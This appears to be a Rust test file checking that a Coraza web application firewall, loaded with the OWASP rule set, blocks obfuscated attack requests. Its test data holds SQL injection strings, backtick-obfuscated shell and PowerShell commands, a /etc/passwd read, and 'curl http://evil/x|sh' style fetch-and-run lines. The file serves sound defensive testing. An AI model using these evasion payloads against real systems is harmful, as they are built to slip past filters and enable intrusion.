// Copyright Coraza Kubernetes Operator contributors.
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
// http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

#![expect(
    clippy::unwrap_used,
    clippy::print_stderr,
    clippy::tests_outside_test_module,
    reason = "CRS regression tests use the pinned rule set and fixed requests, and report a skipped run"
)]

//! Detection regressions checked against the pinned CRS release.
//!
//! The tree is the one `make crs-fetch` puts in `envoy-coraza/crs`, as the `crs` group of
//! `benches/micro.rs` uses it. It is not tracked, so each test prints a message and passes
//! when it is absent; CI fetches it before the feature-matrix test run.

use std::{
    fmt::Write as _,
    path::Path,
    sync::{Arc, OnceLock},
};

use coraza::{
    Waf,
    seclang::{Parser, RECOMMENDED_CONF},
};

#[path = "common/rules_dir.rs"]
mod rules_dir;

/// The CRS tree fetched by `make crs-fetch`.
const CRS: &str = concat!(env!("CARGO_MANIFEST_DIR"), "/../envoy-coraza/crs");

/// The recommended configuration, blocking, then the CRS at `paranoia`, or `None` without the tree.
fn compile(paranoia: u8, multiphase: bool) -> Option<Waf> {
    if !Path::new(CRS).join("rules").is_dir() {
        eprintln!("skipped: no CRS tree at {CRS}; run `make crs-fetch`");
        return None;
    }
    let crs = rules_dir::load(Path::new(CRS)).unwrap();
    let mut parser = Parser::new().with_rule_data(Arc::new(crs));
    parser.config_mut().multiphase_evaluation = multiphase;
    parser.from_string(RECOMMENDED_CONF).unwrap();
    parser
        .from_string(&format!(
            "SecRuleEngine On\n\
             SecAction \"id:900000,phase:1,pass,nolog,setvar:tx.blocking_paranoia_level={paranoia},\
             setvar:tx.detection_paranoia_level={paranoia}\"\n\
             Include crs-setup.conf.example\n\
             Include rules/*.conf\n"
        ))
        .unwrap();
    Some(parser.into_waf().unwrap())
}

/// The CRS engines for `paranoia` 1 to 3, without and with multiphase evaluation, compiled once.
fn engines(paranoia: u8) -> &'static [Waf] {
    static PL1: OnceLock<Vec<Waf>> = OnceLock::new();
    static PL2: OnceLock<Vec<Waf>> = OnceLock::new();
    static PL3: OnceLock<Vec<Waf>> = OnceLock::new();
    let cell = match paranoia {
        1 => &PL1,
        2 => &PL2,
        _ => &PL3,
    };
    cell.get_or_init(|| {
        [false, true]
            .into_iter()
            .filter_map(|multiphase| compile(paranoia, multiphase))
            .collect()
    })
}

/// One request: the interrupting rule and the ids of the rules that matched.
fn run(waf: &Waf, uri: &str, content_type: Option<&str>, body: &[u8]) -> (Option<i32>, Vec<i32>) {
    run_with_headers(waf, uri, content_type, body, &[("User-Agent", "curl/8.0")])
}

/// Like `run`, with `headers` in place of the default `User-Agent`.
fn run_with_headers(
    waf: &Waf,
    uri: &str,
    content_type: Option<&str>,
    body: &[u8],
    headers: &[(&str, &str)],
) -> (Option<i32>, Vec<i32>) {
    let mut tx = waf.new_transaction();
    tx.process_uri(uri, if body.is_empty() { "GET" } else { "POST" }, "HTTP/1.1");
    tx.add_request_header("Host", "example.com");
    for (name, value) in headers {
        tx.add_request_header(name, value);
    }
    tx.add_request_header("Accept", "*/*");
    if let Some(content_type) = content_type {
        tx.add_request_header("Content-Type", content_type);
        tx.add_request_header("Content-Length", body.len().to_string());
    }
    if tx.process_request_headers().is_none() {
        tx.process_request_body(body);
    }
    let matched = tx.matched_rules().iter().map(|rule| rule.rule.id()).collect();
    (tx.interruption().map(|interruption| interruption.rule_id), matched)
}

/// Assert that every engine at `paranoia` blocks, through `rule`, the request that `send` makes to it; `request`
/// names that request in a failure message.
fn assert_blocked(paranoia: u8, rule: i32, request: &str, send: impl Fn(&Waf) -> (Option<i32>, Vec<i32>)) {
    for (waf, multiphase) in engines(paranoia).iter().zip([false, true]) {
        let (interruption, matched) = send(waf);
        assert!(
            matched.contains(&rule),
            "{rule} must match {request} (multiphase={multiphase}), matched {matched:?}"
        );
        assert_eq!(
            interruption,
            Some(949_110),
            "multiphase={multiphase}, matched {matched:?}"
        );
    }
}

/// Assert that every engine at `paranoia` blocks the request through `rule`.
fn assert_blocked_by(paranoia: u8, rule: i32, uri: &str, content_type: Option<&str>, body: &[u8]) {
    assert_blocked(paranoia, rule, &format!("{uri} {body:?}"), |waf| {
        run(waf, uri, content_type, body)
    });
}

/// Assert that every engine at `paranoia` blocks a request whose `header` is `value`, through `rule`.
fn assert_header_blocked_by(paranoia: u8, rule: i32, header: &str, value: &str) {
    assert_blocked(paranoia, rule, &format!("{header}: {value:?}"), |waf| {
        run_with_headers(waf, "/", None, b"", &[(header, value)])
    });
}

/// A `GET /?x=` request whose value is `value`, percent-encoded.
fn query(value: &str) -> String {
    let mut uri = String::from("/?x=");
    for byte in value.bytes() {
        if byte.is_ascii_alphanumeric() {
            uri.push(char::from(byte));
        } else {
            write!(uri, "%{byte:02X}").unwrap();
        }
    }
    uri
}

/// A multipart upload of one file named `filename`.
fn upload(filename: &str) -> Vec<u8> {
    format!(
        "--BOUND\r\nContent-Disposition: form-data; name=\"f\"; filename=\"{filename}\"\r\n\
         Content-Type: text/plain\r\n\r\nhello\r\n--BOUND--\r\n"
    )
    .into_bytes()
}

const FORM: Option<&str> = Some("application/x-www-form-urlencoded");
const MULTIPART: Option<&str> = Some("multipart/form-data; boundary=BOUND");

/// CRS ships `SecRuleUpdateTargetById 930120 "!ARGS_NAMES:/^json\.profile[.\w\-]*$/"`: under
/// multiphase it must still inspect the value of that field.
#[test]
fn crs_930120_inspects_the_value_of_a_json_profile_field_under_multiphase() {
    let body = br#"{"profile":".aws/credentials"}"#;
    assert_blocked_by(1, 930_120, "/", Some("application/json"), body);
}

/// A JSON member whose value is `{}` or `[]` published no name, so an operator or class name there passed every rule.
#[test]
fn crs_sees_the_name_of_a_json_member_with_an_empty_value() {
    for (rule, body) in [
        (942_290, r#"{"password":{"$ne":{}}}"#),
        (942_290, r#"{"user[$ne]":[]}"#),
        (944_130, r#"{"java.lang.Runtime":{}}"#),
    ] {
        assert_blocked_by(1, rule, "/", Some("application/json"), body.as_bytes());
    }
    for waf in engines(1) {
        let body = br#"{"user":"admin","opts":{},"tags":[],"rows":[{},[]]}"#;
        let (interruption, matched) = run(waf, "/", Some("application/json"), body);
        assert_eq!(interruption, None, "matched {matched:?}");
    }
}

#[test]
fn crs_path_rules_see_through_windows_path_forms() {
    assert_blocked_by(1, 930_130, "/.git::$INDEX_ALLOCATION", None, b"");
    for value in [
        "/etc/.::$INDEX_ALLOCATION/passwd",
        "C:%5cwindows%5c.::$INDEX_ALLOCATION%5crepair%5csetup.log",
        "./C:boot.ini",
        "C:/windows/win.ini/..:x",
        "C:.//.history",
        "x%5c.git%5c.",
    ] {
        assert_blocked_by(1, 930_120, &format!("/?x={value}"), None, b"");
    }
}

/// A negated anchored `@rx` must see the whole value, not one of its lines.
#[test]
fn negated_anchored_rx_rules_see_the_whole_value() {
    // 920120: `%0a` in a file name decodes to LF under `t:urlDecodeUni`.
    assert_blocked_by(1, 920_120, "/upload", MULTIPART, &upload("x' or 1=1-- %0a.jpg"));
    assert_blocked_by(2, 942_200, "/login", FORM, b"q=x,0x41'%0aabc");
    assert_blocked_by(2, 942_440, "/login", FORM, b"q=1;--%0a1");
}

/// 933180 takes the byte path; a newline inside the call's parentheses must not hide it.
#[test]
fn crs_933180_sees_a_php_call_split_by_a_newline() {
    assert_blocked_by(1, 933_180, "/x", FORM, b"x=$f(%0a1)");
}

/// `t:cmdLine` removes the backtick, so the obfuscated commands match the plain ones.
#[test]
fn backtick_obfuscated_commands_block_at_paranoia_level_1() {
    assert_blocked_by(1, 932_120, &query("Invoke`-`Expression $x"), None, b"");
    assert_blocked_by(1, 932_120, &query("Get`-`Content C:\\secret.txt"), None, b"");
    assert_blocked_by(1, 932_160, &query(";c``at /e``tc/pa``sswd"), None, b"");
}

/// 932270 takes the backtick as the byte before `~+`/`~-`. `t:cmdLine` keeps a backtick whose
/// next byte that is not removed is `~`, so a word byte before the backtick or a removed quote,
/// backslash or caret after it does not hide the substitution, and a closed one is caught too (keeping
/// every backtick, as Go does, misses ``a`~+` `` and `` `~+` ``: the closing backtick is neither
/// the end nor a digit).
#[test]
fn crs_932270_sees_a_backtick_tilde_substitution() {
    for value in [
        "`~+`", "a`~+`", "a`~+", "a`~+1`", "a`~-1`", "cd`~-", "x`~+2", "a``~+1", "a`\"~+", "a`'~-", "a`\\~+", "a`^~+",
        "a`^~-2",
    ] {
        assert_blocked_by(1, 932_270, &query(value), None, b"");
    }
}

/// CRS 932140 (PL1) needs the space or `)` directly before `in(`, `do` and `defined`, `exist`,
/// `errorlevel`, `cmdextversion`. `PowerShell` drops a backtick before a letter in a double-quoted
/// string, so `t:cmdLine` must not leave one between that space and the keyword.
#[test]
fn crs_932140_sees_a_powershell_backtick_before_a_windows_keyword() {
    for value in [
        "cmd /c \"if `defined x calc\"",
        "cmd /c \"for /f %i `in ('whoami') `do calc\"",
        "if `exist c:\\x calc",
        "if `not exist x calc",
        "if `errorlevel 1 calc",
        "if `cmdextversion 2 calc",
        "for %i `in (x) `do calc",
        "for %i in(x)`do calc",
    ] {
        assert_blocked_by(1, 932_140, &query(value), None, b"");
    }
}

/// A rule with `t:cmdLine` that misses on a value with a backtick is evaluated again on the reading that keeps every
/// backtick, as Go's `t:cmdLine` does. So PL3 rule 932238 sees a backtick command start (``echo `whoami` ``), which
/// the reading that removes the backtick (``Proc`ess`` is one word to 932120) turns into a word, and the request keeps
/// the inbound score of 5 that 932238 adds, as in Go.
#[test]
fn crs_932238_sees_a_backtick_command_start() {
    for value in [
        "foo`whoami`",
        "foo`whoami",
        "`~`whoami",
        "echo `whoami`",
        "x;`whoami`",
        ")`whoami`",
        "echo `\"whoami\"`",
        ">`whoami",
        "a(`whoami`",
        "a)`whoami`",
        "a,`whoami`",
        "a;`whoami`",
        "a<`whoami`",
        "a>`whoami`",
        "x,`whoami`",
        "for /f %i `in(`whoami`) do echo %i",
        "for /f \"usebackq\" %i in (`whoami`) do echo %i",
        "@{[`whoami`]}",
    ] {
        assert_blocked_by(3, 932_238, &query(value), None, b"");
        for (waf, multiphase) in engines(1).iter().zip([false, true]) {
            let (interruption, matched) = run(waf, &query(value), None, b"");
            assert_eq!(
                interruption,
                Some(949_110),
                "{value:?} must block at PL1 (multiphase={multiphase}), matched {matched:?}"
            );
        }
    }
}

/// 932237 reads the request path and `User-Agent` and `Referer` at PL3, with the same chain as 932238, so it sees a
/// backtick command start there too.
#[test]
fn crs_932237_sees_a_backtick_command_start_in_the_path_and_the_headers() {
    for value in ["x`whoami`", "foo`uname -a"] {
        for header in ["User-Agent", "Referer"] {
            assert_header_blocked_by(3, 932_237, header, value);
        }
    }
    assert_blocked_by(3, 932_237, "/a/x%60whoami%60", None, b"");
    assert_blocked_by(3, 932_237, "/a/foo%60uname%20-a", None, b"");
}

/// CRS 932140 (PL1) needs a space or `)` before `if`, `for`, `exist` and `defined`, so `t:cmdLine` removing a backtick
/// in a word, ``x`if``, glued `xif` and the request passed at PL1: Go keeps the backtick, and blocks. A rule that
/// misses is read again as Go reads it, so each blocks through 932140 at every paranoia level.
#[test]
fn crs_932140_sees_a_backtick_that_ends_a_word_before_a_windows_keyword() {
    for value in [
        "x`if exist x del x",
        "1`for %a in (x) do calc",
        "x`if defined x echo y",
        "if exist`x del x",
    ] {
        for paranoia in 1..=3 {
            assert_blocked_by(paranoia, 932_140, &query(value), None, b"");
        }
    }
}

/// The reading that removes the backtick keeps every catch it had: a backtick inside a word of a `PowerShell` command
/// (932120) and of a shell one (932160), in the same request as one that needs it kept.
#[test]
fn the_reading_that_removes_a_backtick_still_catches_what_it_caught() {
    assert_blocked_by(1, 932_120, &query("x`if `Start`-Proc`ess calc"), None, b"");
    assert_blocked_by(1, 932_160, &query("x`if exist x;c``at /e``tc/pa``sswd"), None, b"");
}

/// CRS 932130 (`[^\)]+` inside `$(...)`) needs a byte between the parentheses, and bash runs an empty
/// command substitution, `` $(``) ``, as nothing: `` c$(``)at `` is `cat`. `t:cmdLine` keeps one backtick
/// when a run of them is all that is between `(` and `)`, so the shell command still matches at PL1.
#[test]
fn crs_932130_sees_an_empty_backtick_substitution() {
    for value in [
        ";c$(``)at /e$(``)tc/pa$(``)sswd",
        "x;c$(``)url http://evil/x|s$(``)h",
        ";w$(``)get http://evil/x",
        "who$(``)ami",
        "w$(``)hoami",
        "$(``)",
        "$(`)",
        "$(``'')",
        "$(\"`\\`^)",
        "$(``) id",
    ] {
        assert_blocked_by(1, 932_130, &query(value), None, b"");
    }
}

/// The glob branch of 932130, `/[0-9A-Z_a-z]*\[[^\]]+\]`, needs a byte inside the brackets too, and bash
/// removes an empty command substitution from a glob: ```/e[^``^]c``` is the pattern `/e[^^]c`, which
/// matches `/etc`, so ``` cat /e[^``^]c/passwd ``` prints the file. `t:cmdLine` keeps one backtick when a run of
/// them is all that is between `[` and `]`, so the glob still matches at PL1.
#[test]
fn crs_932130_sees_an_empty_backtick_glob_bracket() {
    for value in [
        "cat /e[^``^]c/passwd",
        "/bin/ca[^``^] /e[^``^]c/passwd",
        "cat /e[^\"``\"^]c/passwd",
    ] {
        assert_blocked_by(1, 932_130, &query(value), None, b"");
    }
}

/// 932131 (PL2) reads `User-Agent` and `Referer` with the same regex as 932130, so it needs the same byte
/// inside `$(...)` and `[...]`.
#[test]
fn crs_932131_sees_an_empty_backtick_substitution_in_a_header() {
    for header in ["User-Agent", "Referer"] {
        for value in [
            ";c$(``)at /e$(``)tc/pa$(``)sswd",
            "who$(``)ami",
            "$(``)",
            "cat /e[^``^]c/passwd",
        ] {
            assert_header_blocked_by(2, 932_131, header, value);
            assert_header_blocked_by(3, 932_131, header, value);
        }
    }
}

/// CRS 932140 (`%+[^ ]+ in\(`) needs a byte after the `%` of a `for` loop, and Windows accepts any character that
/// is not a digit as the loop variable, a backtick included: `` for %` in (x) do calc `` runs `calc`. `t:cmdLine`
/// keeps one backtick when the last byte it wrote before the run is `%` (`%` at the command line, `%%` in a batch
/// file), so the command still blocks at PL1.
#[test]
fn crs_932140_sees_a_backtick_loop_variable() {
    for value in [
        "for %` in (x) do calc",
        "for %%` in (x) do calc",
        "for /f %` in ('whoami') do calc",
        "for /f %%` in ('whoami') do calc",
        "for /l %%` in (1,1,3) do calc",
        "for /d %^` in (*) do calc",
        "cmd /c \"for %` in (x) do calc\"",
    ] {
        for paranoia in 1..=3 {
            assert_blocked_by(paranoia, 932_140, &query(value), None, b"");
        }
    }
}

/// CRS 4.31 932120 (PL1) matches a `PowerShell` command only after `t:cmdLine` removes the backtick. The reading that
/// removes it is not always the one that exposes the command (Go's and `PowerShell`'s readings differ on a backtick
/// before `n`, `0` or a newline), so the rule must be evaluated on those readings when the first misses.
#[test]
fn crs_932120_sees_a_powershell_command_behind_a_backtick_escape() {
    for value in [
        "iex \"`n`Start-Process calc\"",
        "iex \"x`n`Start-Process calc\"",
        "iex(\"`n`Start-Process calc\")",
        "iex x`n`Get-Date",
        "\"`n`Start-Process calc\"|iex",
        "iex \"Get-Process`nx\"",
        "iex \"1`nWrite-Output RAN\"",
        "Start-Pro`cess`0calc",
    ] {
        assert_blocked_by(1, 932_120, &query(value), None, b"");
    }
}

/// CRS 942100 (PL1) is `@detectSQLi`. A `MariaDB` `/*M!` executable comment was read as a plain comment, so its
/// statement was dropped and the request passed every CRS rule at PL1. It blocks through 942100 at every level.
#[test]
fn crs_942100_sees_a_mariadb_executable_comment() {
    for value in ["/*M!50000 1*/ OR 1=1", "/*M!50000union*/select 1"] {
        for paranoia in 1..=3 {
            assert_blocked_by(paranoia, 942_100, &query(value), None, b"");
        }
    }
}

/// A backend that drops bytes that are not UTF-8 reads `1' OR 1=1-- `.
#[test]
fn crs_942100_sees_an_injection_split_by_a_byte_that_is_not_utf8() {
    for value in [
        "1'%ff%20OR%201=1--%20",
        "1%80%20AND%201=1--%20",
        "1'%20having%201%9c=1--",
    ] {
        assert_blocked_by(1, 942_100, &format!("/?x={value}"), None, b"");
    }
}

/// Control bytes that SQL Server reads as blanks did not end a word in the detector, so `1<0x01>or<0x01>1=1`
/// passed every CRS rule at PL1. The detector's lexer reads a missed value again with them ending words, then
/// with them blank in backtick identifiers too, and `@detectSQLi` gets that from
/// `libperfusion::sqli_with_strict_fallback`; the operator no longer retries itself.
#[test]
fn crs_942100_sees_control_bytes_used_as_blanks() {
    for value in [
        "x'\u{1}or\u{1}'1'='1",
        "admin'\u{1}or\u{1}1=1--",
        "1\u{1}or\u{1}1=1",
        "1;drop\u{1f}table\u{1f}users",
        "1 or `if\u{1}exists`(1)",
    ] {
        for paranoia in 1..=3 {
            assert_blocked_by(paranoia, 942_100, &query(value), None, b"");
        }
    }
}

/// A `--` comment with text after a string the value closed, `admin'-- -`, passed every CRS rule at PL1.
#[test]
fn crs_942100_sees_a_comment_with_text_after_an_injected_string() {
    for value in ["admin'-- -", "admin'-- x", "1'-- -"] {
        for paranoia in 1..=3 {
            assert_blocked_by(paranoia, 942_100, &query(value), None, b"");
        }
    }
}

/// An end-of-line comment stops before its line break, so the same terminators followed by one passed every CRS
/// rule at PL1. An application that trims its input sends them without it.
#[test]
fn crs_942100_sees_a_comment_terminator_followed_by_a_line_break() {
    for value in ["admin'#\n", "admin'-- \n", "admin'-- -\n", "admin'-- -\r\n"] {
        for paranoia in 1..=3 {
            assert_blocked_by(paranoia, 942_100, &query(value), None, b"");
        }
    }
}

/// An XML parser gives an application each line end of an attribute value as a space, but that of a reference as
/// written, which ends a comment in `MySQL`. The value as written passed every CRS rule at PL1, and so does one with
/// each of them as a space.
#[test]
fn crs_942100_sees_an_xml_attribute_value_as_an_application_reads_it() {
    let order_by = |line_end: &str| ["1", "order", "by", "10--", "-"].join(line_end);
    let after_comment = "1#&#10;order\nby\n10--\n-".to_owned();
    for value in [order_by("\n"), order_by("\r"), order_by("\r\n"), after_comment] {
        let body = format!("<r a=\"{value}\"/>");
        for paranoia in 1..=3 {
            assert_blocked_by(paranoia, 942_100, "/", Some("application/xml"), body.as_bytes());
        }
    }
}

/// A token keeps 31 bytes of a comment, and the terminator rules took that for its end, so padding the comment to 32
/// bytes passed every CRS rule at PL1. So did a control byte after the `--`, which opens a comment in `MySQL`.
#[test]
fn crs_942100_sees_a_padded_comment_terminator_and_a_control_byte_after_the_dashes() {
    let padding = "a".repeat(60);
    for value in [
        format!("admin'-- {padding}"),
        format!("admin'#{padding}"),
        "admin'--\u{1}x".to_owned(),
    ] {
        for paranoia in 1..=3 {
            assert_blocked_by(paranoia, 942_100, &query(&value), None, b"");
        }
    }
}

/// A flag quoted in text has no white space after its `--`, so it is not a terminator: no CRS rule matches at PL1.
#[test]
fn crs_pl1_passes_a_quoted_command_line_flag() {
    for value in ["Use '--dry-run' first", "'--force' option"] {
        for (waf, multiphase) in engines(1).iter().zip([false, true]) {
            let (interruption, matched) = run(waf, &query(value), None, b"");
            assert_eq!(
                interruption, None,
                "{value} (multiphase={multiphase}), matched {matched:?}"
            );
        }
    }
}

/// The CRS denies this `Content-Type` through 949110 with 403; rule 200100 of the recommended configuration runs
/// first and denies it with 400.
#[test]
fn rule_200100_denies_a_non_ascii_content_type_before_the_crs() {
    for (waf, multiphase) in engines(1).iter().zip([false, true]) {
        let (interruption, matched) = run(waf, "/", Some("appl\u{130}cation/json"), br#"{"a":1}"#);
        assert_eq!(
            interruption,
            Some(200_100),
            "multiphase={multiphase}, matched {matched:?}"
        );
    }
}

/// Rule 921180 writes the name of a repeated argument into its message, which the error log line has before its fields.
#[test]
fn crs_921180_does_not_let_an_argument_name_forge_an_error_log_field() {
    // `a" [id "1"] [client "6.6.6.6"]`, twice.
    let name = "a%22%20%5Bid%20%221%22%5D%20%5Bclient%20%226.6.6.6%22%5D";
    for waf in engines(3) {
        let mut tx = waf.new_transaction();
        tx.process_uri(format!("/?{name}=1&{name}=2"), "GET", "HTTP/1.1");
        tx.process_request_headers();
        tx.process_request_body(b"");
        let matched = tx
            .matched_rules()
            .iter()
            .find(|rule| rule.rule_id() == 921_180)
            .unwrap();
        let line = matched.error_log();
        assert!(line.contains("HTTP Parameter Pollution ("), "{line}");
        for (field, real) in [("[id \"", "[id \"921180\"]"), ("[client \"", "[client \"\"]")] {
            assert_eq!(line.matches(field).count(), 1, "{line}");
            assert!(line.contains(real), "{line}");
        }
    }
}
